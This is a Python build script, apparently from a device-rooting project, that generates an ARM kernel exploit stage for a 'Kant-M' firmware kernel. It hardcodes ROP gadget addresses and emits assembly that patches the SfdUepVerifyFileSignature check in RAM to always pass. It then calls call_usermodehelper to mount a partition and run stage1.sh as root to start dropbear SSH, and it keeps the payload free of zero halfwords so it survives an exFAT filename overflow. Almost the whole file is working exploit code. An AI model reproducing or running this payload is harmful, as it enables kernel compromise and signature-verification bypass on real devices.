#!/usr/bin/env python3
# SPDX-License-Identifier: AGPL-3.0-only
# Kant-M adaptation; see docs/PROVENANCE.md.
"""Build the fixed-cave dropbear kernel stage for the Kant-M (T-KTMAKUC) kernel.

Kant-M chain addresses (all instruction-verified against the shipped
kernel.bin, base 0xc0008000, and cross-checked via __ksymtab where exported):

    coherent      0xc001bfbc  v7_coherent_kern_range
    umh           0xc00389c4  call_usermodehelper
    park          0xc0506f44  schedule_timeout_uninterruptible
    uep           0xc0211c70  SfdUepVerifyFileSignature
    ldm_ip        0xc051adec  ldm ip,{r2,r3,r4,r7,r8,sb,sl,sp,lr,pc}
    trampoline    0xc0417e58  mov r6,r4; blx r9
    copy_window   0xc0100904  mov r2,r5; mov r1,ip; mov r0,r6; blx r3
    memcpy        0xc023e740
    save_r1       0xc00a27b8  str r1,[r4]; sub sp,fp,#0x1c; ldm ...
    flush_wrapper 0xc001254c  add r1,r4,#0x1c; mov r0,r4; bl coherent; ...

This tool uses clang's integrated ARM assembler (no arm-none-eabi toolchain on
this host) and extracts .text with pyelftools.

Every u16 is checked: a 0x0000 halfword would terminate that 30-byte exFAT
name fragment before the remaining bytes were copied.
"""
import argparse
import os
import shutil
import struct
import subprocess
import tempfile

# Minimal kernel command: mount the payload partition ourselves (the glob over
# /opt/media/* found nothing, so storaged is not auto-mounting p2), then source
# the dropbear bootstrap.  Kept short (overflow ~1.83 KB, no loop).
DROPBEAR_COMMAND = (
    "mkdir -p /mnt;mount /dev/sda2 /mnt 2>/dev/null;[ -r /mnt/stage1.sh ]&&. /mnt/stage1.sh"
)

PROFILES = {
    # Validated SSH-root variant: patch UEP in RAM, mount p2, run stage1.sh.
    "kant-m-dropbear": {
        "coherent": 0xC001BFBC,
        "umh": 0xC00389C4,
        "park": 0xC0506F44,
        "uep": 0xC0211C70,
        "path": "/bin/bash",
        "command": DROPBEAR_COMMAND,
    },
}


def asm_string(s):
    """Escape a Python string for a GNU-as double-quoted .asciz directive."""
    out = s.replace("\\", "\\\\").replace('"', '\\"')
    if "\n" in out or "\r" in out:
        raise SystemExit("command must be a single line")
    return out


def emit(profile, command_override=None):
    p = dict(PROFILES[profile])
    if command_override is not None:
        p["command"] = command_override
    patch = ""
    if p["uep"] is not None:
        patch = f"""
    ldr     r0, uep_addr
    ldr     r1, uep_word0
    str     r1, [r0]
    ldr     r1, uep_word1
    str     r1, [r0, #4]
    add     r1, r0, #8
    ldr     r3, coherent_addr
    blx     r3
"""
    return f""".syntax unified
.arm
.global _start
.section .text
_start:
{patch}
    ldr     r4, saved_ip_addr
    ldr     sp, [r4]
    sub     sp, sp, #256
    adr     r0, path
    str     r0, [sp, #16]
    adr     r4, arg_c
    str     r4, [sp, #20]
    adr     r4, command
    str     r4, [sp, #24]
    mov     r4, #1
    sub     r4, r4, #1
    str     r4, [sp, #28]
    add     r1, sp, #16
    mov     r2, #1
    sub     r2, r2, #1
    mov     r3, #1
    sub     r3, r3, #1
    ldr     r4, umh_addr
    blx     r4
1:  movw    r0, #0xffff
    movt    r0, #0x7fff
    ldr     r4, park_addr
    blx     r4
    b       1b

path:       .asciz "{asm_string(p['path'])}"
arg_c:      .asciz "-c"
command:    .asciz "{asm_string(p['command'])}"
    .balign 4, 0x41
coherent_addr: .word 0x{p['coherent']:08x}
umh_addr:      .word 0x{p['umh']:08x}
park_addr:     .word 0x{p['park']:08x}
saved_ip_addr: .word 0xc0008d00
""" + (f"""uep_addr:       .word 0x{p['uep']:08x}
uep_word0:      .word 0xe3a00002
uep_word1:      .word 0xe12fff1e
""" if p["uep"] is not None else "")


def extract_text(obj_path):
    from elftools.elf.elffile import ELFFile
    with open(obj_path, "rb") as f:
        e = ELFFile(f)
        sec = e.get_section_by_name(".text")
        if sec is None:
            raise SystemExit("assembled object has no .text")
        return sec.data()


def disasm(blob, base=0):
    from capstone import Cs, CS_ARCH_ARM, CS_MODE_ARM
    md = Cs(CS_ARCH_ARM, CS_MODE_ARM)
    for i in md.disasm(blob, base):
        print(f"{i.address:08x}: {i.bytes.hex():<10} {i.mnemonic:<8} {i.op_str}")


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--profile", choices=PROFILES, default="kant-m-dropbear")
    ap.add_argument("--out", required=True)
    ap.add_argument("--command", help="override the bash -c command string")
    ap.add_argument("--keep-asm", help="write the generated .S here")
    ap.add_argument("--disasm", action="store_true")
    a = ap.parse_args()

    clang = shutil.which("clang")
    if not clang:
        raise SystemExit("clang not found")
    src_text = emit(a.profile, a.command)
    if a.keep_asm:
        open(a.keep_asm, "w").write(src_text)
        print(f"wrote {a.keep_asm}")
    with tempfile.TemporaryDirectory(prefix="kant-stage-") as td:
        src = os.path.join(td, "stage.S")
        obj = os.path.join(td, "stage.o")
        open(src, "w").write(src_text)
        subprocess.run(
            [clang, "-target", "armv7-none-eabi", "-march=armv7-a",
             "-c", src, "-o", obj],
            check=True)
        blob = extract_text(obj)

    if len(blob) % 4:
        raise SystemExit(f".text length {len(blob)} is not 4-byte aligned")
    zeros = [i for i in range(0, len(blob), 2)
             if struct.unpack_from("<H", blob, i)[0] == 0]
    if zeros:
        raise SystemExit(
            f"generated payload contains zero halfwords at "
            f"{[hex(x) for x in zeros]}")
    open(a.out, "wb").write(blob)
    print(f"wrote {a.out}: {len(blob)} bytes, zero_halfwords=[]")
    if a.disasm:
        disasm(blob)


if __name__ == "__main__":
    main()
